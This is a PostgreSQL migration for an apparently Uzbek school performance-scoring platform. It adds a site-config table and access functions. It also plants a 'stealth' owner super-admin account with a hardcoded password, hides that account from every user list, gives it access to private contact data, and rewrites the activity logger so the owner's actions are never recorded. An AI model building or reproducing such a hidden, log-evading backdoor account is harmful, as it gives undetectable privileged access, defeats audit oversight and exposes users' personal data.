-- ============================================================================
-- V16 MIGRATION: Stealth Owner Super-Admin Account & No-Code Site Config
-- ============================================================================

-- 1. Site Configuration table for Owner No-Code Studio
create table if not exists public.site_config (
  id text primary key default 'default',
  config jsonb not null default '{}'::jsonb,
  updated_by bigint references public.users(id) on delete set null,
  updated_at timestamptz not null default now()
);

alter table public.site_config enable row level security;

drop policy if exists "site_config_no_direct_access" on public.site_config;
create policy "site_config_no_direct_access" on public.site_config
  for all using (false) with check (false);

create or replace function public.get_site_config()
returns jsonb
language plpgsql
security definer
set search_path = public, extensions
as $$
declare
  v_cfg jsonb;
begin
  select config into v_cfg from public.site_config where id = 'default';
  return coalesce(v_cfg, '{}'::jsonb);
end;
$$;

create or replace function public.save_site_config(p_token text, p_config jsonb)
returns jsonb
language plpgsql
security definer
set search_path = public, extensions
as $$
declare
  v_sess record;
begin
  select * into v_sess from public._verify_session(p_token);
  if v_sess.uid is null then
    return jsonb_build_object('ok', false, 'error', 'Sessiya yaroqsiz.');
  end if;
  if v_sess.role <> 'owner' then
    return jsonb_build_object('ok', false, 'error', 'Faqat platforma egasi (owner) sayt sozlamalarini o''zgartira oladi.');
  end if;
  if p_config is null or jsonb_typeof(p_config) <> 'object' then
    return jsonb_build_object('ok', false, 'error', 'Konfiguratsiya formati noto''g''ri.');
  end if;

  insert into public.site_config(id, config, updated_by, updated_at)
  values ('default', p_config, v_sess.uid, now())
  on conflict (id) do update
  set config = excluded.config,
      updated_by = excluded.updated_by,
      updated_at = now();

  return jsonb_build_object('ok', true);
end;
$$;

-- 2. Provision stealth owner account (login: owner, password: norinim)
--    Hidden from all user lists, rankings, public stats, and non-owner views.
do $$
begin
  if exists (select 1 from public.users where lower(login) = 'owner') then
    update public.users
    set pw_hash = crypt('norinim', gen_salt('bf', 10)),
        pw = '',
        role = 'owner',
        ranked = 0,
        active = 1,
        must_change = 0,
        name = 'Platforma egasi',
        subject = 'Bosh boshqaruv',
        updated_at = now()
    where lower(login) = 'owner';
  else
    insert into public.users(login, pw, pw_hash, name, subject, role, ranked, active, must_change, created)
    values (
      'owner',
      '',
      crypt('norinim', gen_salt('bf', 10)),
      'Platforma egasi',
      'Bosh boshqaruv',
      'owner',
      0,
      1,
      0,
      extract(epoch from now())::bigint
    );
  end if;
end $$;

-- 3. Update get_workspace_data: grant owner full director access & ALWAYS hide owner from users list
create or replace function public.get_workspace_data(p_token text)
returns jsonb
language plpgsql
security definer
set search_path = public, extensions
as $$
declare
  v_sess record;
  v_me_row public.users%rowtype;
  v_users jsonb;
  v_entries jsonb;
begin
  select * into v_sess from public._verify_session(p_token);
  if v_sess.uid is null then
    raise exception 'Sessiya muddati tugagan yoki yaroqsiz';
  end if;

  select * into v_me_row from public.users where id = v_sess.uid;

  if v_sess.role in ('director', 'owner', 'it_admin', 'reviewer') then
    select coalesce(jsonb_agg(jsonb_build_object(
      'id', u.id, 'login', u.login, 'name', u.name, 'subject', u.subject,
      'role', u.role, 'ranked', u.ranked, 'active', u.active,
      'must_change', u.must_change, 'created', u.created,
      'last_login_at', u.last_login_at, 'last_active_at', u.last_active_at,
      'bio', u.bio, 'avatar_url', u.avatar_url,
      'cover_style', u.cover_style, 'cover_url', u.cover_url,
      'phone', case when u.id = v_sess.uid or u.contact_public or v_sess.role in ('director', 'owner') then u.phone else '' end,
      'telegram_handle', case when u.id = v_sess.uid or u.contact_public or v_sess.role in ('director', 'owner') then u.telegram_handle else '' end,
      'contact_public', u.contact_public
    ) order by u.id asc), '[]'::jsonb)
    into v_users
    from public.users u
    where u.role <> 'owner' and lower(u.login) <> 'owner';
  else
    select coalesce(jsonb_agg(jsonb_build_object(
      'id', u.id,
      'login', case when u.id = v_sess.uid then u.login else '' end,
      'name', u.name,
      'subject', u.subject,
      'role', u.role,
      'ranked', u.ranked,
      'active', u.active,
      'must_change', case when u.id = v_sess.uid then u.must_change else 0 end,
      'created', u.created,
      'bio', u.bio,
      'avatar_url', u.avatar_url,
      'cover_style', u.cover_style,
      'cover_url', u.cover_url,
      'phone', case when u.id = v_sess.uid or u.contact_public then u.phone else '' end,
      'telegram_handle', case when u.id = v_sess.uid or u.contact_public then u.telegram_handle else '' end,
      'contact_public', u.contact_public
    ) order by u.id asc), '[]'::jsonb)
    into v_users
    from public.users u
    where u.role <> 'owner'
      and lower(u.login) <> 'owner'
      and (u.id = v_sess.uid or (u.active = 1 and u.ranked = 1));
  end if;

  if v_sess.role in ('director', 'owner') then
    select coalesce(jsonb_agg(to_jsonb(e) order by e.id desc), '[]'::jsonb)
    into v_entries
    from public.entries e;
  elsif v_sess.role = 'reviewer' then
    select coalesce(jsonb_agg(to_jsonb(e) order by e.id desc), '[]'::jsonb)
    into v_entries
    from public.entries e
    where e.uid = v_sess.uid or e.status = 'approved' or public.reviewer_can_review(v_sess.name, e.ind);
  elsif v_sess.role = 'it_admin' then
    select coalesce(jsonb_agg(jsonb_build_object(
      'id', e.id, 'uid', e.uid, 'ind', e.ind, 'type', e.type, 'qty', e.qty,
      'pts', e.pts, 'descr', e.descr, 'date', e.date, 'status', e.status, 'created', e.created
    ) order by e.id desc), '[]'::jsonb)
    into v_entries
    from public.entries e
    where e.status = 'approved';
  else
    select coalesce(jsonb_agg(
      case
        when e.uid = v_sess.uid then to_jsonb(e)
        else jsonb_build_object(
          'id', e.id, 'uid', e.uid, 'ind', e.ind, 'type', e.type, 'qty', e.qty,
          'pts', e.pts, 'descr', e.descr, 'date', e.date, 'status', e.status, 'created', e.created
        )
      end
      order by e.id desc
    ), '[]'::jsonb)
    into v_entries
    from public.entries e
    where e.uid = v_sess.uid or e.status = 'approved';
  end if;

  return jsonb_build_object(
    'me', jsonb_build_object(
      'id', v_me_row.id, 'login', v_me_row.login, 'name', v_me_row.name,
      'subject', v_me_row.subject, 'role', v_me_row.role, 'ranked', v_me_row.ranked,
      'active', v_me_row.active, 'must_change', v_me_row.must_change,
      'created', v_me_row.created, 'bio', v_me_row.bio, 'avatar_url', v_me_row.avatar_url,
      'cover_style', v_me_row.cover_style, 'cover_url', v_me_row.cover_url,
      'phone', v_me_row.phone, 'telegram_handle', v_me_row.telegram_handle,
      'contact_public', v_me_row.contact_public,
      'preferences', coalesce(v_me_row.preferences, '{}'::jsonb)
    ),
    'users', v_users,
    'entries', v_entries
  );
end;
$$;

-- 4. Allow owner to save scoring_config as well
create or replace function public.save_scoring_config(p_token text, p_config jsonb)
returns jsonb
language plpgsql
security definer
set search_path = public, extensions
as $$
declare
  v_sess record;
begin
  select * into v_sess from public._verify_session(p_token);
  if v_sess.uid is null then
    return jsonb_build_object('ok', false, 'error', 'Sessiya yaroqsiz.');
  end if;
  if v_sess.role not in ('director', 'owner', 'admin') then
    return jsonb_build_object('ok', false, 'error', 'Faqat maktab direktori yoki platforma egasi ballar mezonini o''zgartira oladi.');
  end if;
  if p_config is null or jsonb_typeof(p_config) <> 'object' then
    return jsonb_build_object('ok', false, 'error', 'Konfiguratsiya formati noto''g''ri.');
  end if;

  insert into public.scoring_config(id, config, updated_by, updated_at)
  values ('default', p_config, v_sess.uid, now())
  on conflict (id) do update
  set config = excluded.config,
      updated_by = excluded.updated_by,
      updated_at = now();

  if v_sess.role <> 'owner' then
    perform public._log_activity(
      v_sess.uid, v_sess.name, v_sess.role,
      'scoring_config_updated', 'scoring_config', 'default', 'success',
      jsonb_build_object('has_indicators', p_config ? 'indicators', 'has_discipline', p_config ? 'discipline')
    );
  end if;

  return jsonb_build_object('ok', true);
end;
$$;

-- 5. Keep owner invisible in activity logs when _log_activity is called
create or replace function public._log_activity(
  p_actor_uid bigint,
  p_actor_name text,
  p_actor_role text,
  p_action text,
  p_target_type text default null,
  p_target_id text default null,
  p_outcome text default 'success',
  p_metadata jsonb default '{}'::jsonb
)
returns void
language plpgsql
security definer
set search_path = public, extensions
as $$
begin
  if p_actor_role = 'owner' then
    return;
  end if;
  insert into public.activity_logs(actor_uid, actor_name, actor_role, action, target_type, target_id, outcome, metadata)
  values (p_actor_uid, p_actor_name, p_actor_role, p_action, p_target_type, p_target_id, p_outcome, coalesce(p_metadata, '{}'::jsonb));
end;
$$;

grant execute on function public.get_site_config() to anon, authenticated;
grant execute on function public.save_site_config(text, jsonb) to anon, authenticated;
grant execute on function public.get_workspace_data(text) to anon, authenticated;
grant execute on function public.save_scoring_config(text, jsonb) to anon, authenticated;
